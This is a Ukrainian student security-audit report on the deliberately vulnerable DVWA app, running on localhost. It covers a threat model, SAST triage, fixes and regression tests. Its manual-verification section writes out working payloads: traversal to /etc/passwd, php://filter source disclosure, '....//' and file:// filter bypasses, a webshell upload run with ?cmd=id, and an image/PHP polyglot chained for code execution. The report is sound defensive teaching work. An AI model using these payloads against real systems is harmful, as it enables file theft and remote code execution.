\begin{titlepage}
\setstretch{1.4}
\centering
Міністерство освіти і науки України\par
Національний технічний університет України\par
«Київський політехнічний інститут імені Ігоря Сікорського»\par
Факультет інформатики та обчислювальної техніки\par
Кафедра інформатики та програмної інженерії\par
\vspace{70pt}
{\bfseries ЗВІТ\par}
з розрахунково-графічної роботи\par
з дисципліни «Безпека програмного забезпечення»\par
\vspace{14pt}
{\bfseries Наскрізний аудит захищеності вебзастосунку DVWA\par}
{\bfseries Завантаження файлів і обхід каталогів\par}
Варіант 8\par
\vspace{60pt}
\begin{flushright}
\begin{minipage}{0.5\textwidth}
\setstretch{1.4}
Виконав студент групи ІП-33\\
Кузьма Даніл Олександрович\\[14pt]
Перевірив\\
Ст. викл. Владислав Соколовський
\end{minipage}
\end{flushright}
\vfill
Київ — 2026\par
\end{titlepage}

\tableofcontents
\newpage

# Вступ {.unnumbered}

**Мета роботи** — набути цілісного досвіду аудиту захищеності програмного застосунку: від побудови моделі загроз до підтвердження вразливостей атаками на розгорнутій цілі, їх усунення у коді цілі та документування результатів.

**Об'єкт аудиту.** Відповідно до варіанта 8, ціллю обрано навчальний вразливий вебзастосунок **DVWA (Damn Vulnerable Web Application)** мовою **PHP**. Профіль аудиту — **завантаження файлів і обхід каталогів**. Аудит виконано над **реальним DVWA**, розгорнутим у власному ізольованому середовищі, а не над моделлю чи переказом коду: усі атаки надсилаються на запущений екземпляр DVWA як автентифікований користувач.

**Середовище розгортання.** Вихідний код DVWA зафіксовано на коміті `5c41a219`. Застосунок працює на вбудованому сервері PHP від імені користувача `www-data`, слухає **лише** `127.0.0.1:8000`; база даних — MariaDB; каталог `hackable/uploads` доступний на запис. Параметр `allow_url_include` увімкнено, що відповідає типовому вразливому стенду DVWA. Повні кроки розгортання — у додатку Б (скрипт `scripts/deploy_dvwa.sh`).

**Межі оцінювання (scope).** Досліджено два модулі DVWA, що відповідають профілю: **File Upload** та **File Inclusion** на рівнях захисту low, medium і high. Інші модулі DVWA та будь-які сторонні системи поза межами оцінювання. Усі дії виконано виключно над власним екземпляром `127.0.0.1`; усі дані синтетичні.

**Використані інструменти.** SAST — `semgrep` із власним набором правил **і** стандартним набором спільноти `semgrep-rules/php`; сканування секретів — `detect-secrets`; аналіз складу (SCA) — перевірка наявності та стану залежностей у дереві DVWA. Ручні атаки виконано через `curl` як автентифікований користувач (cookie `PHPSESSID` і `security`); значення сесійного токена `PHPSESSID` у звіті та журналах замасковано, а cookie `security` (рівень захисту) наведено повністю. Регресійні тести надсилають HTTP-запити до запущеного DVWA.

**Структура.** Роботу виконано у п'ять етапів: модель загроз; автоматизований аналіз із тріажем; ручне підтвердження вразливостей; усунення у коді DVWA з регресійними тестами; рекомендації.

\newpage

# Опис системи та модель загроз

## Опис системи та активи

DVWA — трирівневий вебзастосунок (PHP + MySQL) із перемиканням рівнів захисту через cookie `security` (low / medium / high / impossible). У межах варіанта розглянуто два модулі обробки файлів. Модуль **File Inclusion** (`vulnerabilities/fi/index.php`) виконує `include($file)`, де `$file` — значення параметра `page`. Модуль **File Upload** (`vulnerabilities/upload/source/*.php`) зберігає завантажений файл у `hackable/uploads/` під ім'ям, похідним від клієнтського.

Активи: **A1** — цілісність серверного середовища (виконання коду); **A2** — конфіденційність файлів сервера (вихідний код, `config.inc.php`, `/etc/passwd`); **A3** — цілісність каталогу завантажень; **A4** — доступність.

## Діаграма потоків даних і межі довіри

На рис. 1.1 наведено DFD із межею довіри. Автентифікований користувач перебуває поза межею; обидва обробники (P1, P2) та сховища (D1–D3) — усередині контейнера DVWA. Червоним позначено потоки загроз: F5 — обхід каталогів до системних файлів; F6 — підключення завантаженого файлу (ланцюг upload → fi).

![Рисунок 1.1 — Діаграма потоків даних DVWA з межею довіри](img/dfd.png)

Ключове спостереження: обидва потоки введення (F1 — вміст та ім'я файлу; F3 — параметр `page`) перетинають межу довіри й потрапляють до файлових операцій без належної перевірки.

## Модель порушника

Розглянуто **зовнішнього автентифікованого користувача** DVWA з низькими привілеями (обліковий запис `admin`/`password`), що діє з мережі. Порушник формує довільні HTTP-запити (підробка `Content-Type`, `multipart`-тіла, маніпуляція `page`), але не має доступу до файлової системи інакше, ніж через досліджувані модулі. Саме ця модель визначає вектор `AV:N/PR:L` в оцінках CVSS.

## Аналіз загроз за методикою STRIDE

Методику застосовано до кожного елемента DFD (табл. 1.1) і до потоків (нижче). «–» — категорія, не релевантна профілю.

**Таблиця 1.1 — Загрози за елементами DFD**

| Елемент | S | T | R | I | D | E |
|---|---|---|---|---|---|---|
| Користувач | чужа сесія | – | немає журналу дій | – | – | – |
| **P1** upload | – | завантаження `.php` | – | шляхи в помилках | великі файли | **RCE (вебшел)** |
| **P2** fi | – | підміна шляху | – | **читання `/etc/passwd`, коду** | `/dev/zero` | запуск коду |
| **D1** uploads | – | запис виконуваного | – | лістинг | заповнення диска | **запуск файлу** |
| **D2** fi/pages | – | підміна сторінки | – | читання поза каталогом | – | – |
| **D3** ФС ОС | – | – | – | **витік конфігурацій, коду** | – | – |

Потоки: **F1** (завантаження) — Tampering (вміст/розширення під контролем клієнта); **F2** (запис у D1) — Elevation (збережений скрипт виконуваний); **F3** (`?page=`) — Information Disclosure/Tampering; **F5** (обхід до D3) — Information Disclosure; **F6** (підключення з D1) — Elevation (ланцюг upload→fi).

## Реєстр ризиків

Оцінки R1–R5 побудовано за CVSS v3.1 для моделі порушника з п. 1.3 (табл. 1.2). Залишковий ризик наведено для стану після усунення (розд. 4).

**Таблиця 1.2 — Реєстр ризиків**

| ID | Загроза | CWE | Вплив (CVSS) | Бал | Залишковий |
|---|---|---|---|---|---|
| R1 | Завантаження → RCE | 434 | C:H/I:H/A:H | 8.8 | Низький |
| R2 | Обхід типу (Content-Type) → RCE | 646 | C:H/I:H/A:H | 8.8 | Низький |
| R3 | Обхід каталогів (читання ФС) | 22 | C:H/I:N/A:N | 6.5 | Низький |
| R4 | Обхід фільтра шляху (`....//`) | 22 | C:H/I:N/A:N | 6.5 | Низький |
| R5 | Розкриття коду (`php://`, `file://`) | 98 | C:H/I:N/A:N | 6.5 | Низький |

Усі оцінки мають спільну частину вектора `AV:N/AC:L/PR:L/UI:N/S:U` (мережевий доступ, низькі привілеї автентифікованого користувача); у таблиці наведено частину впливу. Після усунення (розд. 4) залишковий ризик для R1–R5 оцінено як низький: технічні вектори закрито й підтверджено регресійними тестами; залишок визначається організаційними чинниками (конфігурація сервера, журналювання).

\newpage

# Автоматизований аналіз захищеності

## Конфігурація інструментів

Аналіз виконано над **деревом DVWA** (а не над переказом коду):

- **SAST** — `semgrep` із двома наборами правил: власним `tools/sast/php-security.yml` (CWE-22/98/434/646) **та** стандартним набором спільноти `semgrep-rules/php/lang/security`. Прогін окремо для вразливих модулів DVWA і для виправлень.
- **SCA** — перевірка складу залежностей дерева DVWA.
- **Сканування секретів** — `detect-secrets` по всьому дереву DVWA.

## Зведення знахідок

**SAST.** На вихідному коді DVWA отримано 8 унікальних знахідок (табл. 2.1): 6 — власними правилами, 2 — стандартними.

**Таблиця 2.1 — Знахідки SAST на коді DVWA**

| # | Правило | Набір | Файл:рядок | CWE |
|---|---|---|---|---|
| S1 | bpz-upload-client-filename | власний | upload/low.php:6 | 434, 646 |
| S2 | bpz-upload-client-filename | власний | upload/medium.php:6 | 434, 646 |
| S3 | bpz-upload-client-filename | власний | upload/high.php:6 | 434, 646 |
| S4 | bpz-blacklist-path-sanitizer | власний | fi/medium.php:8 | 22 |
| S5 | bpz-content-type-trust | власний | upload/medium.php:10 | 646 |
| S6 | bpz-content-type-trust | власний | upload/impossible.php:11 | 646 |
| S7 | tainted-filename | спільнота | fi/high.php:7 | 22 |
| S8 | unlink-use | спільнота | upload/impossible.php:54 | — |

Шляхи вказано скорочено (без `source/`); повні — у `tools/sast/semgrep-dvwa-*.json`.

**SCA.** Дерево DVWA **не містить** маніфестів залежностей (`composer.json`, `package.json`) і зовнішніх бібліотек під керуванням пакетного менеджера, тому `composer audit` не має що аналізувати. Висновок SCA: керованих сторонніх залежностей немає; ризик зосереджено у власному коді застосунку. (Це коректний результат для DVWA; він відрізняється від типового SCA-звіту з CVE саме через відсутність маніфесту.)

**Секрети.** `detect-secrets` позначив 11 файлів у дереві DVWA (повний звіт — `tools/secrets/detect-secrets-dvwa.json`), серед них `README*.md`, `vulnerabilities/cryptography/source/low.php`, `vulnerabilities/api/src/*`. Додатково вручну виявлено типовий жорстко закодований пароль БД `p@ssw0rd` у `config/config.inc.php.dist`.

## Тріаж знахідок

Для кожної знахідки визначено, істинна вона чи хибнопозитивна/очікувана (табл. 2.2).

**Таблиця 2.2 — Тріаж знахідок**

| Знахідка | Вердикт | Обґрунтування |
|---|---|---|
| S1–S3 (client filename) | **Істинні** | Ім'я збереження формується з basename клієнтського імені на всіх рівнях. Підтверджено (V4–V6). |
| S4 (blacklist sanitizer) | **Істинна** | Чорний фільтр підрядків у medium обходиться послідовністю `....//`. Підтверджено (V2). |
| S5 (content-type trust) | **Істинна** | Рівень medium приймає файл за заголовком Content-Type. Підтверджено (V5). |
| S6 (content-type у impossible) | **Хибнопозитивна** | Збіг у еталонному `impossible.php`, що не є вразливим рівнем. |
| S7 (tainted-filename, fi high) | **Істинна** | Перевірка `fnmatch(file*)` не обмежує шлях; обходиться `file://`. Підтверджено (V3). |
| S8 (unlink-use) | **Хибнопозитивна** | Легітимне видалення в еталонному `impossible.php`. |
| Секрети DVWA (11) | **Очікувані** | Переважно навмисні артефакти завдань DVWA й типові/тестові облікові дані, а не витік реальних секретів; у наш scope входить лише дефолтний пароль БД у `config`. |

**Обмеження SAST.** Власні правила не позначили прямий `include($file)` у `fi/index.php` (сток відокремлений від джерела параметра через проміжну змінну) — цей випадок перекрив стандартний набір (S7) і ручна перевірка (розд. 3). Це обґрунтовує поєднання кількох наборів правил і ручного етапу.

\newpage

# Ручна перевірка та підтвердження вразливостей

Підтверджено шість вразливостей атаками на **запущений DVWA** (`127.0.0.1:8000`) як автентифікований користувач. Нижче наведено сирі запити й відповіді; значення сесійного токена `PHPSESSID` замасковано (`…`) з міркувань безпеки, а cookie `security` (рівень захисту) наведено повністю. Повні журнали — у каталозі `evidence/` (з тим самим маскуванням токена). Зведення — табл. 3.1.

**Таблиця 3.1 — Підтверджені вразливості**

| ID | Вразливість | Модуль / рівень | CWE | CVSS |
|---|---|---|---|---|
| V1 | Читання файлів ОС (traversal/absolute/`php://filter`) | FI / low | 22, 98 | 6.5 |
| V2 | Обхід чорного фільтра шляху (`....//`) | FI / medium | 22 | 6.5 |
| V3 | Обхід `fnmatch('file*')` через `file://` | FI / high | 98 | 6.5 |
| V4 | Необмежене завантаження → RCE | Upload / low | 434 | 8.8 |
| V5 | Обхід типу (Content-Type) → RCE | Upload / medium | 434, 646 | 8.8 |
| V6 | Поліглот зображення+PHP, підключений через FI → RCE | Upload+FI / high | 434, 98 | 8.8 |

## V1. File Inclusion (low) — читання файлів ОС (CWE-22/98)

```
REQUEST:  GET /vulnerabilities/fi/?page=/etc/passwd
Cookie:   PHPSESSID=…; security=low
RESPONSE (verbatim excerpt):
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
```

Працюють також traversal (`?page=../../../../../../etc/passwd`) і розкриття вихідного коду через `php://filter`:

```
REQUEST:  GET /vulnerabilities/fi/?page=php://filter/convert.base64-encode/resource=source/low.php
RESPONSE: PD9waHANCg0KLy8gVGhlIHBhZ2Ugd2Ugd2lzaCB0byBkaXNwbGF5DQokZmlsZSA9...
          (base64 -> "<?php // The page we wish to display $file = $_GET['page'];")
```

![Рисунок 3.1 — File Inclusion (low): читання /etc/passwd (пейлоад видно в рядку адреси)](img/shot_fi_low.png)

**Оцінка.** `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N` = **6.5**. CWE-22, CWE-98.

## V2. File Inclusion (medium) — обхід чорного фільтра (CWE-22)

Рівень medium видаляє підрядки `../`. Вкладена послідовність `....//` згортається назад у `../`:

```
REQUEST:  GET /vulnerabilities/fi/?page=....//....//....//....//....//etc/passwd
Cookie:   PHPSESSID=…; security=medium
RESPONSE: root:x:0:0:root:/root:/bin/bash
```

![Рисунок 3.2 — File Inclusion (medium): обхід фільтра «../» послідовністю «....//»](img/shot_fi_medium.png)

**Оцінка.** `6.5` (той самий вектор). CWE-22.

## V3. File Inclusion (high) — обхід `fnmatch` через `file://` (CWE-98)

Рівень high вимагає, щоб `page` відповідав `fnmatch("file*", …)`. Обгортка `file://` задовольняє шаблон:

```
REQUEST:  GET /vulnerabilities/fi/?page=file:///etc/passwd
Cookie:   PHPSESSID=…; security=high
RESPONSE: root:x:0:0:root:/root:/bin/bash

REQUEST:  GET /vulnerabilities/fi/?page=../../etc/passwd   (звичайний обхід — заблоковано)
RESPONSE: ERROR: File not found!
```

![Рисунок 3.3 — File Inclusion (high): обхід fnmatch через обгортку file://](img/shot_fi_high.png)

**Оцінка.** `6.5`. CWE-98.

## V4. File Upload (low) — необмежене завантаження → RCE (CWE-434)

```
REQUEST:  POST /vulnerabilities/upload/   (multipart: uploaded=shell.php, Upload=Upload)
Cookie:   PHPSESSID=…; security=low
RESPONSE: <pre>../../hackable/uploads/shell.php succesfully uploaded!</pre>

REQUEST:  GET /hackable/uploads/shell.php?cmd=id
RESPONSE: uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

Команда ОС виконана з правами процесу вебсервера (`www-data`) — повне віддалене виконання коду.

![Рисунок 3.4 — File Upload (low): веб-шел виконує команди ОС від імені www-data](img/shot_upload_low.png)

**Оцінка.** `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H` = **8.8**. CWE-434. OWASP A04:2021.

## V5. File Upload (medium) — обхід типу за Content-Type → RCE (CWE-434/646)

Рівень medium приймає файл за заголовком `Content-Type`. Надсилаємо PHP-код, підробивши заголовок на `image/jpeg`:

```
REQUEST:  POST /vulnerabilities/upload/   (uploaded=shell.php; Content-Type: image/jpeg)
Cookie:   PHPSESSID=…; security=medium
RESPONSE: <pre>../../hackable/uploads/shell.php succesfully uploaded!</pre>
          GET /hackable/uploads/shell.php?cmd=id -> uid=33(www-data) …
```

![Рисунок 3.5 — File Upload (medium): завантаження PHP підробкою Content-Type](img/shot_upload_medium.png)

**Оцінка.** `8.8`. CWE-434, CWE-646. OWASP A05:2021.

## V6. File Upload (high) + FI — поліглот зображення/PHP → RCE (CWE-434/98)

Рівень high перевіряє розширення (jpg/png) і `getimagesize()`. Файл `fileshell.jpg` із заголовком `GIF89a` і дописаним PHP проходить обидві перевірки. Завантажений файл підключають через модуль FI відносним шляхом, і дописаний PHP виконується. Включення через FI high обгорткою `file://` потребувало б абсолютного шляху сервера; відносний шлях через FI low дає ідентичний результат без його розкриття:

```
REQUEST:  POST /vulnerabilities/upload/   (uploaded=fileshell.jpg: GIF89a + PHP)
Cookie:   PHPSESSID=…; security=high
RESPONSE: <pre>../../hackable/uploads/fileshell.jpg succesfully uploaded!</pre>

REQUEST:  GET /vulnerabilities/fi/?page=../../hackable/uploads/fileshell.jpg&cmd=id
RESPONSE: uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

![Рисунок 3.6 — File Upload (high)+FI: поліглот .jpg підключено через FI → RCE](img/shot_upload_high.png)

**Оцінка.** `8.8`. CWE-434, CWE-98. Ланцюг демонструє, чому модулі треба виправляти разом.

\newpage

# Усунення вразливостей і регресійне тестування

Виправлення застосовано **до коду DVWA** — замінено `vulnerabilities/fi/source/{low,medium,high}.php` та `vulnerabilities/upload/source/{low,medium,high}.php` (скрипт `scripts/apply_fixes.sh`; повернення — `revert_fixes.sh`). Логіка винесена у багаторазові класи `PathGuard` і `UploadValidator` (`lib/`).

## Контрзахід обходу каталогів (V1–V3)

`fi_fixed.php` перед `include($file)` перевіряє `page` класом `PathGuard`: заборона обгорток (`php://`, `file://`, `http://`) і NUL-байта, канонізація `realpath()` та **білий список** дозволених сторінок (`include.php`, `file1..3.php`). Недозволене введення завершує обробник до `include()`:

```php
$guard = new PathGuard(realpath(__DIR__.'/..'), ['include.php','file1.php','file2.php','file3.php']);
try { $guard->resolve($file); $file = basename($file); }
catch (Throwable $e) { echo "ERROR: File not found!"; exit; }
```

Білий список робить обхід неможливим навіть за хибної канонізації, а заборона обгорток закриває `php://filter` і `file://`.

![Рисунок 4.1 — Після виправлення: той самий file://-обхід заблоковано (PathGuard)](img/shot_fix_fi.png)

## Контрзахід небезпечного завантаження (V4–V6)

`upload_fixed.php` використовує `UploadValidator`: білий список **розширень**, перевірка **реального вмісту** (`getimagesize`/`finfo`), **відповідність розширення фактичному типу** (блокує поліглот GIF/PHP з ім'ям `.jpg` — V6), обмеження розміру та **випадкове серверне ім'я**. На відміну від попередньої версії, за відсутності читабельного `tmp_name` валідатор **відхиляє** файл (а не пропускає перевірку вмісту).

```php
$ext = strtolower(pathinfo($name, PATHINFO_EXTENSION));         // білий список
$info = getimagesize($tmp);                                     // реальний тип
if (!in_array($ext, self::TYPE_EXT[$info[2]] ?? [], true)) …    // ext ↔ вміст
$stored = bin2hex(random_bytes(16)) . '.' . $ext;               // ім'я від клієнта не залежить
```

![Рисунок 4.2 — Після виправлення: веб-шел відхилено (UploadValidator)](img/shot_fix_upload.png)

## Регресійні тести (реальні HTTP-атаки)

Набір `tests/attack_test.php` входить у DVWA як автентифікований користувач, виставляє рівень безпеки через `security.php` і надсилає ті самі атаки, що в розділі 3; кожен тест стверджує **блокування**. Тому на невиправленому DVWA тести падають, на виправленому — проходять.

**Таблиця 4.1 — Результати регресійного прогону**

| Стан DVWA | Безпекових тестів заблоковано | Легітимна функція | Підсумок |
|---|---|---|---|
| **До виправлення** (стоковий) | 0 з 9 (усі атаки успішні) | працює | 1/10 |
| **Після виправлення** | 9 з 9 | працює (PNG прийнято, `include.php` доступний) | **10/10** |

Фрагмент прогону «після» (`evidence/tests_after.txt`):

```
ok   - FI low: /etc/passwd заблоковано
ok   - FI high: file:// заблоковано
ok   - Upload low: shell.php відхилено
ok   - Upload high: GIF/PHP-поліглот .jpg відхилено
ok   - Upload: справжній PNG прийнято (функціональність збережено)
# passed 10, failed 0
```

Перевірка «після» вручну: `?page=/etc/passwd` → `ERROR: File not found!`; завантаження `shell.php` → `<pre>Extension not allowed</pre>`, а подальший `GET /hackable/uploads/shell.php` → `HTTP 404`; поліглот → `<pre>Extension does not match content</pre>`.

## Повторний SAST і зведення «до/після»

Повторний прогін обох наборів правил на виправленому коді дав **0 знахідок**.

**Таблиця 4.2 — Зведення «до/після»**

| Перевірка | До | Після |
|---|---|---|
| SAST (власні + спільнота) | 6 істинних (+2 знахідки, з них 2 хибні) | 0 |
| Регресійні HTTP-тести | атаки успішні | 9/9 заблоковано, функція збережена |
| SCA | керованих залежностей немає | без змін |
| Секрети | 11 файлів (очікувані) | дефолтний пароль БД → `.env`/`getenv` |

## Вбудовування перевірок у CI/CD

Перевірки винесено у конвеєр (`.github/workflows/security.yml`) із **трьома завданнями**: регресія (розгортає DVWA з сервісом MariaDB, застосовує виправлення й ганяє HTTP-атаки), SAST (fail-the-build на ERROR) і сканування секретів, щоб усунені дефекти не повернулися.

\newpage

# Рекомендації та залишкові ризики

## Пріоритезований план

**Таблиця 5.1 — План усунення**

| Пріоритет | Захід | Ризики | Статус |
|---|---|---|---|
| 1 | Перевірка вмісту + білий список розширень + випадкове ім'я; заборона виконання PHP у `hackable/uploads` | R1, R2 | Виконано (4.2) |
| 2 | `PathGuard`: канонізація + білий список + заборона обгорток | R3–R5 | Виконано (4.1) |
| 3 | Винести завантаження за webroot; заголовки `X-Content-Type-Options`, CSP | R1 | Рекомендовано |
| 4 | Прибрати дефолтний пароль БД з `config` у `.env`; журналювання відмов | Секрети/Repud. | Рекомендовано |

## Рекомендації (глибокий захист)

Зберігати завантаження поза webroot або на домені без виконання скриптів; застосувати принцип мінімальних привілеїв для процесу вебсервера; інтегрувати SAST і сканування секретів у CI/CD із критерієм проходження; періодично переглядати конфігурацію та журнали доступу до файлів.

## Залишкові ризики

Після усунення залишковий ризик для R1–R5 — низький: технічні вектори закрито й підтверджено регресійними тестами на реальному DVWA. Залишок визначається організаційними чинниками: конфігурація сервера (заборона виконання у каталозі завантажень), повнота журналювання та керування секретами конфігурації.

\newpage

# Висновки {.unnumbered}

У розрахунково-графічній роботі виконано наскрізний аудит захищеності **реального DVWA** за профілем варіанта 8 (завантаження файлів і обхід каталогів).

1. Побудовано модель загроз: DFD з межею довіри, модель порушника, STRIDE для шести елементів і шести потоків, реєстр із п'яти ризиків із векторами CVSS v3.1 (два — 8.8, три — 6.5) і залишковим ризиком.

2. Проведено автоматизований аналіз дерева DVWA: SAST двома наборами правил (власний + спільноти) дав 8 знахідок; виконано тріаж (6 істинних, 2 хибнопозитивні). Чесно зафіксовано, що DVWA не містить маніфестів залежностей (SCA), а `detect-secrets` позначив 11 очікуваних артефактів.

3. Ручними атаками на запущений DVWA підтверджено шість вразливостей на рівнях low/medium/high обох модулів із сирими запитами й відповідями, реальним RCE від імені `www-data`, CVSS та CWE.

4. Усунуто вразливості **у коді DVWA** (контрзаходи `PathGuard` і `UploadValidator`); регресійні HTTP-тести падають на невиправленому DVWA і проходять (9/9) на виправленому, зберігаючи легітимну функціональність; повторний SAST — 0 знахідок.

5. Сформовано пріоритезований план і рекомендації з інтеграцією перевірок у CI/CD.

Мету роботи досягнуто: пройдено повний цикл аудиту реальної цілі, вразливості підтверджено атаками й закрито виправленнями у коді DVWA.

\newpage

# Перелік посилань {.unnumbered}

1. DVWA — Damn Vulnerable Web Application [Електронний ресурс]. — Режим доступу: https://github.com/digininja/DVWA
2. OWASP Top 10:2021 [Електронний ресурс]. — Режим доступу: https://owasp.org/Top10/
3. CWE-22: Improper Limitation of a Pathname to a Restricted Directory / MITRE. — https://cwe.mitre.org/data/definitions/22.html
4. CWE-98: Improper Control of Filename for Include/Require in PHP / MITRE. — https://cwe.mitre.org/data/definitions/98.html
5. CWE-434: Unrestricted Upload of File with Dangerous Type / MITRE. — https://cwe.mitre.org/data/definitions/434.html
6. CWE-646: Reliance on File Name or Extension of Externally-Supplied File / MITRE. — https://cwe.mitre.org/data/definitions/646.html
7. CVSS v3.1 Specification Document / FIRST. — https://www.first.org/cvss/v3.1/specification-document
8. OWASP Cheat Sheet Series: File Upload; Path Traversal. — https://cheatsheetseries.owasp.org/
9. Semgrep documentation; semgrep-rules. — https://semgrep.dev/docs/ ; https://github.com/semgrep/semgrep-rules
10. detect-secrets / Yelp. — https://github.com/Yelp/detect-secrets
11. Shostack A. Threat Modeling: Designing for Security. — Wiley, 2014.
12. Кримінальний кодекс України, статті 361–363-1. — https://zakon.rada.gov.ua/laws/show/2341-14

\newpage


```{=latex}
\titleformat{name=\section,numberless}{\normalfont\normalsize\bfseries\centering}{}{0pt}{}
```

# Додаток А. Повний набір власних правил SAST {.unnumbered}

Файл `tools/sast/php-security.yml` — 4 правила: `bpz-user-input-file-read` (CWE-22/98), `bpz-blacklist-path-sanitizer` (CWE-22), `bpz-upload-client-filename` (CWE-434/646), `bpz-content-type-trust` (CWE-646). Повний текст — у репозиторії.

# Додаток Б. Розгортання DVWA {.unnumbered}

```bash
git clone https://github.com/digininja/DVWA $DVWA && git -C $DVWA checkout 5c41a219
# MariaDB: створити БД dvwa й користувача dvwa/p@ssw0rd
cp $DVWA/config/config.inc.php.dist $DVWA/config/config.inc.php
runuser -u www-data -- php -d allow_url_include=On -S 127.0.0.1:8000 -t $DVWA
# відкрити /setup.php -> Create/Reset Database; увійти admin/password
```

# Додаток В. Виправлення та регресійні тести {.unnumbered}

Повні лістинги — у репозиторії: `lib/path_guard.php`, `lib/upload_validator.php`, `fixes/fi_fixed.php`, `fixes/upload_fixed.php`, `tests/attack_test.php`; застосування — `scripts/apply_fixes.sh`. Зміни у вихідних файлах DVWA як рецензований diff — `fixes/dvwa-source.patch` (6 файлів: `vulnerabilities/fi/source/*`, `vulnerabilities/upload/source/*`).

# Додаток Г. Репозиторій та результати перевірок {.unnumbered}

Репозиторій містить виправлення, тести, конфігурації й звіти перевірок, скрипти розгортання та сирі журнали атак (`evidence/`). Код DVWA не входить у репозиторій і підтягується скриптом розгортання (зафіксований коміт `5c41a219`).

Репозиторій: `__________________________` (комміт: `__________`).
